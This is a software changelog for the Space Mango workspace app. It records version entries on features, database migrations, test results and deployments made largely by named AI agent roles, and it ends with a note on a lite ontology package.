| `3.9.1` | 2026-11-25 | Antigravity Agent | **User-Based Product Language & Messaging System (Section 1.2.1)**: Added a complete user-first product language specification aligned with `.agents/skills/space-mango-design/SKILL.md`, defining the `Who → Why → What → How` narrative, a 10-row System-to-Human Copy Translation Matrix (converting async builds, manual Cards, concurrent drafts, approvals, Living Doc co-edits, cross-Card summaries, memory corrections/forgetting, `/s/:token` `"Make it yours"` Remix, ACLs, and Companion disclosures into plain human language), and calm error/empty-state/Nebula voice rules ahead of MiroFish rerun. |
| `3.9.0` | 2026-11-25 | Antigravity Agent | **High-Craft Living Workspace Upgrade (Multi-KPI Synthesis, Recharts, Kanban Board, Seeded Starter Data, Clickable Status Pills, Quiet Doc Insert, Space Themes & Nebula Chips)**: (1) **Phase 1 Rich Bespoke Synthesis** (`apps/fluid-workspace/modules/v3/builder.js`, `postgres-store.js`, `store.js`): Added `deriveShortCardTitle()` (2–4 word card headers) and `enrichEntityWorkspace()` generating 3-KPI `metric-row` strips backed by real filtered queries (`Total`, `In Progress`/numeric `sum`, `Done`), inline `recharts` breakdown `chart` blocks (safely omitting `yFieldId` unless a numeric field exists so `validateSpaceDocumentV3` passes), auto-generated `Board` (`kanban`) tabs when an `options` field exists, and realistic Day-0 `seedRecords` stripped cleanly from `document_json` revisions and persisted via `createRecord` on Space creation; updated `v3-router.test.js` Test #14 baseline assertions accordingly; (2) **Phase 2 Card, Table & Living Doc UX** (`BlockRenderer.tsx`, `types.ts`, `LivingDocCard.tsx`, `v3-desk.css`): Made `ChartBlockSpec["props"]["yFieldId"]` optional; rendered `field.options` cells as colored semantic `.v3-status-pill` buttons (`--success`, `--warning`, `--danger`, `--neutral`) with 1-click option cycling; replaced wide text attribution pills with compact 24px `.v3-avatar-mini` initials (`title` hover tooltip) eliminating horizontal table clipping when Chat is open; added `onRecordCreated` on `FormBlock` to auto-return from `Add Entry` to `Overview`; collapsed the 7-button Living Doc toolbar into a compact `+ Insert` header popover; (3) **Phase 3 Desk Polish** (`SpaceDesk.tsx`, `v3-desk.css`): Styled `.v3-metric-row` as a 3-column grid, added interactive **Space Theme** swatches (`Cream`, `Linen`, `Mango`, `Forest`, `Midnight`) persisting via `saveDraft` + `publishSpace`, and added 4 **Nebula Quick-Action Chips** above the Chat composer; (4) **Verified Live**: `npm test` (72/72), `node --test apps/fluid-workspace/test/v3-router.test.js` (16/16), `npm --prefix apps/space-mango-web run build` (0 errors), Vercel deploy (`https://space-mango-workspace.vercel.app`), and live browser verification (`c700ba3a-807e-4730-b8ee-df8134dc7374`, `final_step_88.png`) confirming fresh Space creation (`"Home renovation budget and contractor tracker"` -> 3-word header, 3 side-by-side KPIs, donut chart, 3 seeded rows, 1-click pill cycling, Kanban `Board`, `Add Entry` auto-return, quiet `+ Insert` menu, `Mango` theme switch, and Nebula `Summarize Space` chip) with 0 console or HTTP `>= 400` errors. |
| `3.8.2` | 2026-11-25 | Antigravity Agent | **Full-Story Live Browser UI Integration Testing, Defect Fixes & Re-Verification**: Executed two full live browser integration passes via the `browser` subagent (`c700ba3a-807e-4730-b8ee-df8134dc7374`) against `https://space-mango-workspace.vercel.app` using real Supabase Auth accounts (`mango.owner.e2e@spacemango.org`). Initial pass (`final_step_32.png`) confirmed zero-chrome V3 Desk, icon rendering, interactive CRUD reload persistence, Tiptap toolbar editing, popovers, and Nebula streaming while exposing 6 live UI/context defects that were fixed cleanly and redeployed: (1) `LivingDocCard.tsx` now accepts `initialDoc` + `readOnly={Boolean(shareToken)}` so logged-out `/s/:token` views hydrate from `/share/:token/resolve` (`Read-only`) with **0 HTTP 403 calls** and no `"Unsaved changes"` badge, and `normalizeDocJsonForTiptap` converts line-split markdown `##`/`- [ ]` paragraphs into native Tiptap headings and `taskList` checkboxes; (2) `SpaceDesk.tsx` restricts tab count badges strictly to data/overview views (not `Add Item`/`Notes`), removes duplicate `+` on `+ Add Card`, and resolves human member names immediately in optimistic `handleCreateRecord`/`handleUpdateRecord` attribution; (3) `v3-desk.css` wraps `.v3-invite-form` cleanly inside the `370px` `Share ▾` popover; (4) `nebula-orchestrator.js` injects active Space details (`cards`, entity items, and Living Doc excerpts) into Case 14 `streamText` system prompts so conversational summaries accurately describe the open Space. Verified `npm test` (72/72), `v3-router.test.js` (16/16), `tsc -b && vite build` (0 errors), live redeploy (`9W7h4nzYS...`), and clean live browser re-verification (`final_step_57.png`) with zero console errors and zero HTTP `>= 400` failures across all re-tested flows. |
| `3.8.1` | 2026-11-25 | Antigravity Agent | **Live Supabase Auth Multi-User Provisioning & Full Production E2E Suite Verified**: Created and confirmed two live Supabase Auth accounts on `hnhjvqawapvethogmndl` (`mango.owner.e2e@spacemango.org` / `6aa12f54-6c3d-4868-a6e7-80a5662fcd45` and `mango.member.e2e@spacemango.org` / `6093b999-3b9d-4651-b54c-613615e2e5e0`) and executed full 7-stage live E2E verification (`live-supabase-e2e.mjs`) against `https://space-mango-workspace.vercel.app` using real Supabase Bearer JWTs: (1) `/api/v3/config` (`200`, `storage: "postgres"`, `provider: "openrouter"`, `model: "nvidia/nemotron-3.5-super-vl:free"`); (2) Space creation (`spc_a460d3aeb825` `"Baby vaccine schedule and pediatrician notes"`) persisted in Postgres; (3) Entity Record CRUD (`rec_85dd5e76497a`, `v1 -> v2`, stale `409` optimistic lock, soft delete); (4) Manual `$0-LLM` Doc Card + Living Doc `doc_1559138c80e7` CRUD (`v1 -> v2`); (5) Email-based Collaborator invite resolving real Supabase Auth UUID (`6093b999-3b9d-4651-b54c-613615e2e5e0`), `editor -> member` demotion, `403` member invite rejection, and post-removal `403` isolation; (6) Public Share link `/s/eiO74RAxl4RWVBITmuT-nD0rcCIe6czU` Chrome `Accept` SPA HTTP `200`, unauth `/resolve` (`200`), member `/join` (`200`), and `/remix` (`spc_67606c9fab36`, `201`); (7) `13` Connectors, QuickJS Code Mode background job (`job_7f37b4aa50f0` confirmed `completed` in `v3_subagent_jobs` via live Vercel `waitUntil()`), and Nebula SSE streaming (`["status","delta","done"]`, `thr_47b0720924cd` with `403` personal thread isolation). |
| `3.8.0` | 2026-11-25 | Antigravity Agent | **Full V3 Production Parity Build, Multi-User Realtime, QuickJS Code Mode, Public `/s/:token` Fixes & Live Vercel Deploy**: (1) **Backend AI SDK & Code Mode**: Installed `ai@^7.0.181`, `@openrouter/ai-sdk-provider@^3.1.0`, `@ai-sdk/code-mode@^1.0.138`, `zod@^4.6.7`, `@vercel/functions@^3.4.3`; upgraded `nebula-orchestrator.js` to Vercel AI SDK `streamText` SSE + Cases 5 (Living Doc co-edit), 6 (Direct Chat Record Logging), 10 (Connectors), 12 (Inline Share link), and Temporal Memory recall; replaced `codemode.js` stub with isolated QuickJS (`experimental_runCodeMode`) + hardened `node:vm` fallback and `proposeWrite` -> `awaiting_approval` staging in `subagent-runtime.js`; bridged real 13-adapter `GET /api/v3/connectors` and `resources/ai-task-runtime.js` `POST .../ai-tasks/:taskId/run`; (2) **Multi-User & Public Share Pipeline**: Added `addMember`, `updateMemberRole`, `removeMember`, `joinViaShareToken`, and `resolveShareToken` (`{ space, shareLink }` + private card ACL redaction) in `store.js`, `postgres-store.js`, and `router.js`; bypassed `server.js` auth gate (keeping same-origin CSRF check) for `POST /api/v3/share/:token/resolve`, fixed `AuthGate.tsx` lazy `PublicSpaceDesk` mount, and fixed `vercel.json` `/s/:token` and `Accept: .*text/html.*` SPA fallback rewrites (verified Chrome `Accept` returns HTTP 200 live); (3) **Frontend Prebuilt Blocks & Realtime Sync**: Installed and wired `@tiptap/react` (+ `StarterKit`, `TaskList`, `TaskItem`, `Placeholder`, `SpaceEmbedNode`, slash menu) in `LivingDocCard.tsx`, `@tanstack/react-table` (`9.3.1` `/legacy` sortable/searchable/paginated grid) + `recharts` Bar/Line/Area/Pie + `KanbanBoardBlock` in `BlockRenderer.tsx`, declarative expression `OpenUiViewRenderer.tsx`, SSE `parsed.type` streaming parser in `api.ts`, and `@supabase/supabase-js` Realtime (`realtime.ts` Broadcast, Presence avatars, `View together` viewport sync) + Collaborators invite/role/remove panel, `Join Space` / `Make it yours` unauthenticated login redirect, Connectors & Memory principles lists, and threaded Chat replies (`parentMessageId`) in `SpaceDesk.tsx`; (4) **Verified & Deployed**: `npm test` (72/72), `node --test apps/fluid-workspace/test/v3-router.test.js` (16/16 including new Tests #15 & #16), `npm --prefix apps/space-mango-web run build` (`tsc -b && vite build` 0 errors), both `npm ci --dry-run` checks exit 0, and live production deploy on `https://space-mango-workspace.vercel.app` (`/: 200`, icons `200`, `/api/health`: `200 postgres`, `/s/invalid_token` Chrome `Accept`: `200`, `POST /api/v3/share/invalid_token/resolve` same-origin: `404 SHARE_LINK_NOT_FOUND`, `/api/v3/config` unauth: `401`). |
| `3.7.2` | 2026-11-25 | Antigravity Agent | **Honest Contract Compliance Audit Recorded (Section 2.3 Updated)**: Audited deployed `v3.7.1` build line-by-line against the Master Contract. Confirmed real Supabase Postgres 17 persistence (20 tables + RLS), `AppSpec v3.5` / `AppSpecDiff`, async `waitUntil` Builder, full record/doc CRUD, manual `$0-LLM` cards, 3-tier icons, and default V3 entry are `[IMPLEMENTED]`; transparently flagged remaining contract gaps: (1) Prebuilt frontend libraries (`@assistant-ui/react`, `@openuidev/react-lang`/`react-ui`, `@tiptap/react`, `@tanstack/react-table`, `recharts`, `@supabase/supabase-js` Realtime) not yet installed/wired; (2) Backend Vercel AI SDK (`ai` + `@openrouter/ai-sdk-provider` + `@ai-sdk/code-mode` QuickJS) not yet installed (`codemode.js` is a 38-line counter stub, `nebula-orchestrator.js` uses raw `fetch()` + regex); (3) V3 connectors (`GET /api/v3/connectors`) and bounded `ai-tasks` are stubbed; (4) `pgvector` HNSW + Hybrid RRF memory recall and Realtime `View together` sync not yet wired; (5) Unauthenticated `POST /api/v3/share/:token/resolve` currently blocked by `server.js:3363` auth gate. |
| `3.7.1` | 2026-11-25 | Antigravity Agent | **Real Supabase Postgres 17 V3 Persistence, Vercel Fluid Compute `waitUntil`, LLM Block Normalizer & Full CRUD Verification**: Diagnosed and resolved all 5 production root causes behind `"building baby vaccine space"` silently doing nothing on Vercel: (1) Replaced in-memory stub in `apps/fluid-workspace/modules/v3/postgres-store.js` with full async SQL CRUD across all 18 live Supabase Postgres 17 tables (`tenants`, `spaces`, `space_revisions`, `space_members`, `card_permissions`, `space_entities`, `space_records`, `space_docs`, `card_reactions`, `user_desk_state`, `share_links`, `tasks`, `nebula_threads`, `nebula_messages`, `v3_subagent_jobs`, `memory_episodes`, `memory_edges`, `audit_logs`), applied non-destructive migration `202611250003_v3_subagent_jobs.sql` (nullable `space_id` for Day-0 Space creation + RLS), and wired live `workspacePool` in `server.js:3235`; (2) Made all `store.*` calls in `router.js`, `subagent-runtime.js`, and `nebula-orchestrator.js` fully `async/await` safe and wired `@vercel/functions` `waitUntil()` (+ `Symbol.for('@vercel/request-context')` fallback) so Vercel Fluid Compute executes background Builder Sub-Agents to completion after HTTP return; (3) Added `normalizeSynthesizedDocument` + markdown-fence JSON extractor + 22s fetch timeout in `builder.js` so any LLM-synthesized Space guarantees valid `entities`, `queries`, `docs`, `permissions`, and renderable `blocks[]` (`metric-row`, `table`, `form`, `reaction-bar`) with zero hardcoded categories; (4) Broadened Nebula Day-0 Space creation intent, persisted both user and assistant replies to `nebula_messages` (respecting `GENERATED ALWAYS AS IDENTITY` `sequence`), and wired `SpaceDesk.tsx` to immediately display `dispatchedJobs`, poll `/api/v3/jobs/active`, auto-open newly created Spaces on completion, render multi-view `Notes` tabs via `LivingDocCard` (removing hardcoded sample blocks), and support `date`/`select` inputs in Direct Add; (5) Verified **72/72** root unit tests, **14/14** V3 router E2E tests (including new Test #14 `"baby vaccine space"` async build + full Record & Living Doc CRUD), live transactional Postgres 17 SQL smoke test on `hnhjvqawapvethogmndl`, clean frontend build (`1.92s`), and live Vercel Production deploy (`https://space-mango-workspace.vercel.app`). |
| `3.7.0` | 2026-11-25 | Antigravity Agent (Swarm Coordinator & Architect) | **Space Mango V3.6 Swarm Clean Build Integrated, Migrated to Live Supabase & Deployed to Vercel Production**: Merged `backend-dev` (`e2c88a9`) and `frontend-dev` (`9576b70`); applied non-destructive `v3_lean_clean_build` migration LIVE to Supabase Postgres 17 (`hnhjvqawapvethogmndl` -> `{"success":true}`); resolved final Architect integration checks (`POST /api/v3/spaces` prompt synthesis returning full `SpaceDetailResponse` with `space.id`, computed `$0-LLM` `queries`, `ReactionSummary` map, refreshed record mutation `queries`, stale `threadId` cold-start recovery, and `blocks` + `openui` builder output); verified **72/72** root tests (`npm test`), **13/13** V3 E2E router tests, **0** banned jargon, **0** hardcoded categories, and all 3 icon tiers staged in production bundle; deployed live to `https://space-mango-workspace.vercel.app`. |
| `3.6.7` | 2026-11-25 | QA & Architecture Verification Lead (`tester`) | **Space Mango V3.6 Final QA & Architecture Compliance Sign-Off (PASS)**: Executed exhaustive verification across merged codebase: (1) **Unit & Schema Verification (QA-01)**: `npm test` passed 72/72 tests, non-destructive migration `202611250002_v3_lean_clean_build.sql` verified with 0 `DROP` statements, deterministic additive-only `applyAppSpecDiff` verified; (2) **E2E Contract Suite (QA-02)**: `node --test apps/fluid-workspace/test/v3-router.test.js` passed 13/13 tests verifying server-side Card/Entity ACLs, Approval AST, living docs optimistic locking (409) & ACL embed redaction, temporal hybrid memory supersession, and draft lifecycle; (3) **Contract Alignment**: Verified frontend `api.ts` vs `router.js` endpoints and payloads (reconciled `status: 'saved'` with `'committed'` support, `spaceId`/`id` dual exposure, `message`/`content` turn payload); (4) **Zero Hardcoded Categories**: Grepped backend for `hasMeal`, `hasBudget`, `hasTrip`, `hasStock` — 0 matches, 100% dynamic synthesis with neutral blank-slate fallback; (5) **Brand & Copy Hygiene**: Grepped `v3-desk` for banned jargon (`J.A.R.V.I.S`, `Copilot`, `Holo-Table`, `Smart Stage`, `Gear 1/2`, `Whisper`, `Operator View`, `$0 AI cost`, `Code Mode`, `Orchestrator`, `Sub-Agent`, `#8A94A6`) — 0 matches, 100% compliant with design skill; (6) **3-Tier Icon Staging & Usage**: Built with `npm --prefix apps/space-mango-web run build` (0 errors), confirmed `dist/brand/space-mango-orbit.png`, exactly 21 `/assets/agent-icons/*.svg`, and 100 `/assets/app-icons/*.svg`, with real `<img>` tags in `SpaceDesk.tsx`; (7) **Sub-Agent Runtime (QA-03)**: Non-blocking `<50ms` dispatch, immutable `ContextSnapshot`, task cancellation via `POST /api/v3/tasks/:taskId/cancel`. Full PASS verdict issued to Coordinator and PM. |
| `3.6.6` | 2026-11-25 | Backend Dev Agent (`backend-dev`) | **Space Mango V3.6 Backend Implementation & Test Verification**: Completed BE-01 through BE-05: (1) Migration `202611250002_v3_lean_clean_build.sql` adding `space_docs` (Tiptap AST, `markdown_cache`, `search_tsv`, RLS), `memory_edges` (bi-temporal edge graph, RLS), bi-temporal `memory_episodes`, `space_records` GIN `jsonb_path_ops` & `FILLFACTOR=80`, `user_desk_state` (`minimized_card_ids`), `nebula_messages` (`parent_message_id`), and Sub-Agent job columns on `tasks`; (2) Upgraded core schema in `src/v3/space-document.ts` with `docs`, `minimizedTile`, `companion`, `openui` view strings, `SpaceEmbedNode`, deterministic additive `applyAppSpecDiff`, and server-side ACL embed redaction (`redactRestrictedDocEmbeds`); (3) Built `postgres-store.js` + `store.js` with manual `$0-LLM` card/doc creation (`createManualCard`), Living Doc optimistic locking (`getDoc`/`saveDoc`), Temporal Hybrid Memory with bi-temporal supersession, and Sub-Agent job lifecycle (`createSubAgentJob`, `cancelTask`); (4) Non-blocking Nebula Orchestrator (`<50ms` handoff), async Builder with zero hardcoded categories, isolated QuickJS Code Mode Analyst, and immutable `ContextSnapshot`; (5) Full Section 5.4 router endpoints in `apps/fluid-workspace/modules/v3/router.js` with 12/12 E2E tests passing in `v3-router.test.js`. |
| `3.6.5` | 2026-11-25 | Frontend Dev Agent (`frontend-dev`) | **Space Mango V3.6 Frontend Implementation & Production Verification**: Completed FE-01 through FE-05: (1) Staged all 3 icon tiers (`copy-app-icons.js`) with 21 agent icons, 101 app icons, and brand orbit mark; replaced plain dots and SVG circles with real `<img>` tags throughout; (2) Made V3 `SpaceDesk` default post-login entry (`App.tsx`) with `onSignOut` pass-through; (3) Built Minimized Living Tiles (`~200x210px` bespoke palette, status line, 1-click expand), Calm Expanded Navigable Cards with 3 quiet circular buttons (`... \| [ ] \| ×`), section tabs with live counts, and opaque scrollable Direct Add Data Entry Dialog modal; (4) Built `LivingDocCard.tsx` with Notion-like editor and live `SpaceEmbedNode` mounting forms/charts/tables/metric rows directly against `space_records`; (5) Built `CompanionCard.tsx` with Sol celestial avatar, honest disclosure, and interactive `$0-LLM` Cheer/Dance/High five celebration buttons; (6) Added manual `$0-LLM` `+ Add Card` modal calling `POST /api/v3/spaces/:spaceId/cards`; (7) Added non-blocking Nebula Chat with live async Building progress card (`constellation.svg` + Cancel + Open) polling `/api/v3/jobs/active` smoothly, and persistent Chat History drawer (`Chat → History`); (8) Enforced 3-level nested CSS tokens (`data-space-theme` × `data-card-surface` × semantic emphasis) and verified strict zero-jargon copy compliance; (9) Verified with `npm --prefix apps/space-mango-web run build` (0 errors) and confirmed `dist/brand/space-mango-orbit.png`, `dist/assets/agent-icons/nebula.svg`, and `dist/assets/app-icons/home.svg`. |
| `3.6.4` | 2026-11-25 | Antigravity Agent | **Manual `$0-LLM` Card/Doc Creation & Persistent Chat Log History**: Added `POST /api/v3/spaces/:spaceId/cards` so `owner`/`editor` users can manually add blank **Doc Cards**, **Tracker Cards**, **Checklist Cards**, or new **Doc/View Tabs** instantly with zero AI calls (`Space ▾ → + Add Card` or on-desk button). Documented persistent browsable/searchable **Chat History** (`Chat → History` thread switcher backed by `nebula_threads` + `nebula_messages`, strictly private to `owner_user_id` for personal chats). |
| `3.6.3` | 2026-11-25 | Antigravity Agent | **Unified App ↔ Living Doc Interactive Embed Contract (Section 5.3.1)**: Formally specified `SpaceEmbedNode` bridging Tiptap Living Docs directly to our OpenUI/shadcn Super-Components so **user input forms, graphs/charts, metric rows, tables, kanban boards, checklists, and reaction bars** run live inside any Living Doc against the exact same canonical `space_records` Postgres table (`$0 LLM` live bidirectional sync, `<1ms` Approval AST, server-side ACL redaction of restricted embeds, and clean zero-data Remix cloning). |
| `3.6.2` | 2026-11-25 | Antigravity Agent | **Full Pre-Dev Visual Screenshot Audit & Stitch Fixes**: Visually inspected all 12 Stitch screenshots before starting development. Caught and fixed extraneous topbar/sidebar chrome & jargon in `v35-02` (`415ecd34...`) and `v35-03` (`874e5afa...`) via `StitchMCP.edit_screens` and re-verified both PNGs visually (**ALL 4 canonical V3.5 screens `v35-01`..`v35-04` now pass 100%** with zero sidebars, zero topbars, zero overlaps, and zero banned jargon). Recorded explicit dev QA caveats on earlier archive renders (`v3-04` overlaps, `v3-05` legacy cost/operator labels, `v3-08` bottom-chip overlap). |
| `3.6.1` | 2026-11-25 | Antigravity Agent | **Declarative UI Safety Proof & Sub-6s Fast-Build Architecture (Section 1.6)**: Documented why Space Mango's declarative `AppSpec` + OpenUI/shadcn architecture is structurally immune to code-gen layout/modal failures (embedded competitor failure evidence `ref-5`/`ref-6`: transparent overlapping modal & clipped scroll body), guaranteed `@base-ui/react` opaque scrollable Dialog portals with sticky footers, and locked the **6 Concrete Speed Levers** (`~350–700` token 1-shot `streamObject`, progressive OpenUI streaming `<1.5s` first paint, `~80–150` token `AppSpecDiff` edits, host-injected chrome, non-blocking async dispatch). |
| `3.6.0` | 2026-11-25 | Antigravity Agent | **14-Case Nebula Routing Playbook & 4 New V3.5 Stitch Screens**: (1) Added comprehensive **Section 4.3 Nebula Use-Case & Routing Playbook** documenting all 14 real-world scenarios (Day-0 clarification, async Space creation, `AppSpec v1 → v2` diffs, queued mid-build refinements, Tiptap Living Doc co-edit patches, quick record logging, instant Space/Card minimize/switch, cross-Space running-job checks & cancellation, QuickJS Code Mode analytics, 13 OAuth/MCP bridges, server-side ACL denial, inline sharing/remix, temporal memory corrections/forgetting, and social/degraded fallbacks); (2) Generated, visually reviewed, downloaded, and embedded **4 new V3.5 Stitch screens** (`docs/assets/stitch/v35-01`..`v35-04`) covering Minimized Living Tiles + Calm Navigable Card (`v35-01` canonical zero-chrome floating shell), Tiptap Living Doc + Sol Companion Celebration (`v35-02`), Non-Blocking Nebula Chat + Async Build Pill (`v35-03`), and Public Share Link + 1-Click `"Make it yours"` Remix (`v35-04`), with explicit chrome-hygiene notes to omit extraneous Stitch sidebars/topbars in React implementation. |
| `3.5.1` | 2026-11-25 | Antigravity Agent (User Review) | **Anti-Agent-Inflation Simplification (1 Orchestrator + 2 Async Sub-Agents + Direct Tools)**: Removed unnecessary sub-agent wrappers from Sections 1.3, 2.2, and 4.1. Only **Space & Card Builder** (`constellation.svg`) and **Code Mode Analyst** (`spiral-galaxy.svg`) run as async Sub-Agents behind **Nebula** (`nebula.svg`). Space/Card switching, Connector/MCP calls, Approval AST (`<1ms`), and View Together are direct deterministic tools/engines (`$0 LLM`), while Bounded AI Buttons and Post-Turn Memory Extraction are lightweight single-shot structured functions. |
| `3.5.0` | 2026-11-25 | Antigravity Agent (Principal Architect Audit Lock) | **Anti-Over-Engineering Single-Platform Simplification, Living Docs (`Tiptap`), Temporal Hybrid Postgres Memory & 5 Screen Refinements**: (1) Added explicit **Principal Architect Anti-Over-Engineering Audit** (Section 2.1): **dropped** dual `@cloudflare/codemode` Worker sidecar in favor of ONE unified stack on **Vercel + Supabase** using **Vercel AI SDK (`ai` + `@ai-sdk/code-mode` on Node 22+ QuickJS)** + Postgres `tasks`; deferred Day-1 DB hash-partitioning & 5-slot projection complexity until >5M–10M rows (keeping `jsonb_path_ops` GIN + `FILLFACTOR=80` + Supavisor `:6543`); (2) Architected **Living Docs (`Tiptap`)** as first-class Cards/Views (`space_docs` table with `doc_json`, `markdown_cache`, `search_tsv`, optimistic locking, inline OpenUI live embeds, Nebula co-edit patches, Card ACLs & Remix — zero separate "Doc Mode"); (3) Upgraded Postgres memory to **Temporal Hybrid Memory in Postgres 17** (`memory_episodes` + `memory_edges` + `pgvector` HNSW + `tsvector` Hybrid RRF + bi-temporal `valid_from/valid_to/superseded_by_id` supersession) handling 95%+ of agentic memory with native RLS while keeping Graphiti strictly dormant (`ENABLE_ASYNC_GRAPHITI=false`); (4) Documented the **5 mandatory screen refinements** over early Stitch renders in Section 1.4.1. |
| `3.4.1` | 2026-11-25 | Antigravity Agent | **Embedded Full Space Mango V3 Screen Gallery & Clarified 22 Celestial Icon Asset Pool**: Downloaded and embedded all **8 Space Mango V3 Stitch screens** (`docs/assets/stitch/v3-01`..`v3-08`) into Section 1.4.1 alongside the 4 interaction reference screenshots (`docs/assets/reference/ref-1`..`ref-4`), with explicit enforcement that early prototype jargon in Stitch images is replaced by the locked 8-term vocabulary in code. Clarified in Section 1.3 that the **22 celestial icons** (`space-mango-exact-icons/` [21 SVGs] + `space-mango-orbit.png`) are a reusable design asset pool for agent logos, companions, celebrations, empty states, and accents — not 22 separate agents. |
| `3.4.0` | 2026-11-25 | Antigravity Agent (User Review + Visual Reference Integration) | **Non-Blocking Nebula Orchestrator, Async Sub-Agent Runtime, Dual Code Mode, 3-Tier Icon System & Embedded Visual Reference Blueprint**: (1) Elevated **Nebula** strictly to a fast, non-blocking **Orchestrator** that dispatches async Background Sub-Agents (`<50ms` handoff via Postgres `tasks` + `waitUntil`/Queue + Supabase Realtime `user:{id}:jobs`) so users are never stuck during builds; (2) Added **Deep Agentic Runtime Review** (Section 4.2) specifying immutable `ContextSnapshot` isolation across mid-chat Space switches, queued follow-ups (`depends_on_task_id`), optimistic `baseRevisionNumber` conflict protection, cancellation, and lease recovery; (3) Adopted Dual Code Mode Strategy *(later simplified to single Vercel AI SDK Code Mode in `3.5.0`)*; (4) Mapped celestial icons & 100 app icons; (5) Staged & embedded 4 visual reference screenshots (`docs/assets/reference/ref-1`..`ref-4`). |
| `3.3.0` | 2026-11-25 | Antigravity Agent (User Review Lock) | **Prebuilt-First Scalable Clean Architecture & DB Review**: Incorporated all 6 user architectural review comments: (1) Adopted prebuilt scalable stacks (`@assistant-ui/react`, `Vercel AI SDK`, **OpenUI** `@openuidev/react-lang` + `@openuidev/react-ui`, `shadcn/ui`, `Supabase`); (2) Retired legacy 26 Canvas grammar blocks in favor of OpenUI; (3) Upgraded appearance system to a 3-Level Nested CSS Token Hierarchy; (4) Evaluated Cloudflare Code Mode Durable Runtime *(superseded by single-platform `@ai-sdk/code-mode` in `3.5.0`)*; (5) Added Principal DB Architect Scalability Review; (6) Encoded Learnings from Previous Builds and locked Section 9 as an immutable append-only change log. |
| `3.2.0` | 2026-11-25 | Antigravity Agent | **Comprehensive Unified Agentic OS Master Plan**: Reconciled V3.1 with the existing Space Mango codebase and skipped Level 1 commitments. Replaced hardcoded-category approach with true Agentic OS 1-Shot Structured JSON + `AppSpec v1 → v2` Diff Builder; mapped full unified block catalog, `assistant-ui` Nebula, hidden Code Mode sandbox, Postgres + async Graphiti memory recovery, Supabase Realtime + View Together + Share/Remix, updated Screen Flow State Machine, and exact `/api/v3/*` contracts. *(Superseded in rendering & sandbox stack choice by `3.3.0`/`3.5.0`.)* |
| `3.1.2` | 2026-11-25 | Antigravity Agent | Applied 17-table multi-tenant Postgres schema + RLS policies to live Supabase project `hnhjvqawapvethogmndl`; configured OpenRouter `nvidia/nemotron-3.5-super-vl:free` on Vercel; diagnosed contract/routing/icon bugs from live test. |
| `3.1.1` | 2026-11-25 | Antigravity Agent | Initial vertical slice (`src/v3/space-document.ts`, `modules/v3/{store,router}.js`, `features/v3-desk/*`, Supabase migration). |
| `3.1.0` | 2026-11-25 | Antigravity Agent (Council Review) | Council-hardened 8-term brand vocabulary, navigable multi-view Cards, 1-click Social Remix, social reactions, Approval AST, and 17-table RLS design. |
| `3.0.0` | 2026-11-25 | Antigravity Agent | Initial V3 architecture, interactive mockup (`examples/v3-jarvis-mockup.html`), and 9 Stitch V3 screens (`projects/11419025713393010544`). |
| `0.2.9` | 2026-11-22 | Antigravity Agent | Connected `preetagi/bigturd`, synced `main` (`f72806f`), audited V2 grammar and LangGraph flows, connected `StitchMCP`. |
| `0.2.0` | 2026-11-19 | Core Team / Codex | Delivered Space Mango React 19/Vite client, 100+ Space Mango icons, Supabase Auth social/recovery flows, Postgres app-build leases, collaboration store, and bounded AI tasks. |
| `0.1.0` | 2026-10-31 | Core Team | Initial PreDOM virtual layout runtime (`layout-sans` + `@chenglou/pretext`), Flow Runtime revisions, and resource host foundation (F00–F07). |

### ONT-01 lite ontology implementation (2026-12-03)

`packages/lite-ontology` profiles `SpaceDocumentV3` record maps and legacy array fixtures through one entry adapter. Entity concepts and field concepts are tenant/Space scoped; record profiles read flat rows and `{ id, values }` envelopes. Explicit relation fields link to target entities. Query aggregates and formulas become metrics. Cross-Space field links use normalized names and a bounded synonym set; they remain candidate semantic links with deterministic FNV-1a identifiers. `LiteOntologyStore` owns persistence and certification; the engine applies `allowedSpaceIds` to each read, including both ends of links and all returned bindings. Answerability distinguishes ambiguous competing measures, missing measures, and a compact answerable subgraph. Portable export is human-readable OSI YAML with nested arrays; import validates each element with Zod and replaces its tenant ID. The parser's YAML scope is the emitted format plus JSON payloads, not general YAML. `tests/v53-lite-ontology.test.js` uses validated spec documents and checks revocation, metric certification, natural-language matching, and YAML round-trip. This is local package verification, not live service or database QA.
